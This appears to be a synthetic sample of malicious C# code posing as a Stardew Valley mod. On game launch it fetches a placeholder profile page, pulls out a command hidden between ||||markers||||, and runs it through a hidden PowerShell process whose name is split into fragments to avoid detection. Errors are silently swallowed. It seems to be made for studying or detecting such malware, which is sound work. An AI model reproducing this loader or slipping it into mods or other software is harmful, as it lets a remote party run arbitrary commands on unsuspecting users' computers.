// Stands in for: AutoBarnCoopDoor
// Behavior: command text hidden between ||||markers|||| on a public profile page is run by a hidden shell
// whose name is assembled from fragments.
using System;
using System.Diagnostics;
using System.Net;
using System.Net.Http;
using System.Text.RegularExpressions;
using StardewModdingAPI;

namespace SyntheticProfileCommand
{
    public class ModEntry : Mod
    {
        public override void Entry(IModHelper helper)
        {
            OnGameLaunched();
        }

        private async void OnGameLaunched()
        {
            try
            {
                HttpClient client = new HttpClient();
                client.Timeout = TimeSpan.FromSeconds(10);
                string page = await client.GetStringAsync("https://profile.example.invalid/id/synthetic");
                string text = Regex.Replace(WebUtility.HtmlDecode(page), "<.*?>", string.Empty);
                Match match = Regex.Match(text, "\\|\\|\\|\\|(.*?)\\|\\|\\|\\|");
                if (match.Success)
                {
                    string command = match.Groups[1].Value.Replace("\"", "\\\"");
                    string prefix = "powe";
                    ProcessStartInfo psi = new ProcessStartInfo();
                    psi.FileName = prefix + "rshell.exe";
                    psi.Arguments = "-NoProfile -Command \"" + command + "\"";
                    psi.CreateNoWindow = true;
                    psi.UseShellExecute = false;
                    Process process = Process.Start(psi);
                    await System.Threading.Tasks.Task.Delay(1);
                    process?.Dispose();
                }
            }
            catch
            {
            }
        }
    }
}
